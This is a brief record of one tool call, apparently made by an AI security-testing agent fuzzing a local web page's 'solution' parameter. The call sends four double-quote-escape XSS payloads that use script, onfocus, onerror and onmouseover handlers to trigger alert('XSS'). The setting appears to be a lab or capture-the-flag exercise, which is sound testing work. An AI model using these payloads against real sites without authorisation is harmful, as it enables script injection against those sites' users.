# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"批量测试双引号逃逸型 XSS payload 在 solution 参数中的反射结果","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":1,"form":{"solution":"{{params(payload)}}"},"fuzztag":true,"keyword":"alert","max-body-size":8192,"method":"POST","timeout":10,"url":"http://127.0.0.1:32972/page","variables":{"payload":["\"\u003e\u003cscript\u003ealert('XSS')\u003c/script\u003e","\" autofocus onfocus=\"alert('XSS')","\"\u003e\u003cimg src=x onerror=\"alert('XSS')\"\u003e","\" onmouseover=\"alert('XSS')\" x=\""]}},"identifier":"xss_quote_escape_variants"}
```

